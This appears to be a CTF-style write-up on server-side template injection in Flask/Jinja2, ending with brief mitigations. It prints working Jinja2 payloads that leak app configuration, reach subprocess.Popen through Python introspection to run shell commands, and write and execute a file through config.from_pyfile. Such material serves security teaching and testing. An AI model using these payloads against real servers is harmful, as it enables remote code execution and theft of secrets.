## Server-Side Template Injection (SSTI) — Python / Flask

**Technical Analysis**

### What is SSTI?

Server-Side Template Injection (SSTI) occurs when **user-controlled input is embedded directly into a server-side template** and rendered without proper sanitization. Unlike XSS, SSTI executes **on the server**, often leading to full remote code execution (RCE).

In Python-based web frameworks (e.g., Flask with Jinja2), SSTI can expose internal objects, runtime classes, configuration secrets, and eventually operating system access.

---

## Initial Observation & Reconnaissance

While testing the application, I observed that user input was reflected and executed inside a template context.

* A reflected JavaScript payload executed, indicating **client-side injection (XSS)**.
* However, XSS was not exploitable further.
* Inspecting the **network requests and response behavior** suggested a **Python backend using a template engine**.

A subtle but important clue: the website name itself referenced “SSTI”, which hinted at the vulnerability class. This reinforced the importance of **paying attention to non-obvious contextual hints** during testing.

---

## Confirming SSTI

To verify whether the template engine was vulnerable, I used a basic arithmetic payload:

```jinja
{{ 9 * 9 }}
```

The server responded with:

```
81
```

This confirmed:

* The input was being evaluated **server-side**
* The backend was executing **Python expressions**
* SSTI was present

---

## Enumerating the Template Context

### Dumping Configuration

```jinja
{{ config }}
```

This exposed application configuration details, confirming:

* Flask/Jinja2 environment
* Sensitive runtime information leakage

Although this did not directly yield the flag, it confirmed **deep access into the server context**.

---

## Accessing Python Classes

To escalate from information disclosure to code execution, I needed to determine whether Python classes were accessible.

```jinja
{{ ''.__class__ }}
```

Output indicated access to the `str` class. This was critical.

---

## Understanding the Exploitation Primitive

### Why This Works (Core Concept)

Python allows introspection via:

* `__class__` → determines an object’s class
* `__mro__` (Method Resolution Order) → reveals inheritance hierarchy
* `__subclasses__()` → lists all classes loaded in runtime

In Python 3:

* **All classes are “new-style”**
* All classes ultimately inherit from `object`
* `object.__subclasses__()` exposes **every class currently loaded**

This creates a powerful attack chain.

---

## Traversing the Inheritance Tree

### Step 1: Climb Up (Inheritance)

```jinja
{{ ''.__class__.__mro__ }}
```

Result:

```python
(str, object)
```

### Step 2: Descend (Runtime Enumeration)

```jinja
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

This returned a **list of all runtime-loaded classes**, including:

* File handlers
* Process execution classes
* Framework internals

---

## Achieving Command Execution

After iterating through the subclasses, I identified `subprocess.Popen`.

```jinja
{{ ''.__class__.__mro__[1].__subclasses__()[414](
    'id',
    shell=True,
    stdout=-1
).communicate() }}
```

This resulted in arbitrary OS command execution within the server context.

At this point, **remote code execution was achieved**.

---

## Alternative Exploitation: Native Flask Objects

Even without relying on `subprocess.Popen`, SSTI can be exploited using **native Flask functionality**.

### Writing a Malicious File

```jinja
{{ ''.__class__.__mro__[2].__subclasses__()[40](
    '/tmp/owned.cfg',
    'w'
).write('<malicious code here>') }}
```

### Executing It via Flask Config

```jinja
{{ config.from_pyfile('/tmp/owned.cfg') }}
```

The `from_pyfile()` method:

* Reads a file
* Executes it in the application context

This enables **arbitrary code execution using only framework-native features**.

---

## Visualizing the Attack Chain

```
'' (string instance)
   ↓ __class__
str (class)
   ↓ __mro__
(str, object)
   ↓ object
object.__subclasses__()
   ↓
All runtime-loaded classes
   ↓
subprocess.Popen / file handlers
   ↓
OS command execution
```

---

## Key Takeaways

1. **Always inspect network traffic** to identify backend technologies.
2. **Template arithmetic (`{{7*7}}`) is the fastest SSTI confirmation** in Python.
3. **`{{ config }}` reveals framework context and misconfigurations.**
4. **Python introspection (`__mro__`, `__subclasses__`) is the core exploitation primitive.**
5. SSTI often escalates from **logic flaw → information disclosure → RCE**.
6. Framework-native features can be just as dangerous as OS-level primitives.

## Defensive Considerations

This vulnerability class can be mitigated by:
- Avoiding dynamic template evaluation of user-controlled input
- Using strict template sandboxing
- Disabling access to Python internals in template contexts
- Applying allowlists for template variables
- Treating template rendering as a trust boundary

Ultimately, SSTI arises from treating templates as presentation logic rather
than executable code.


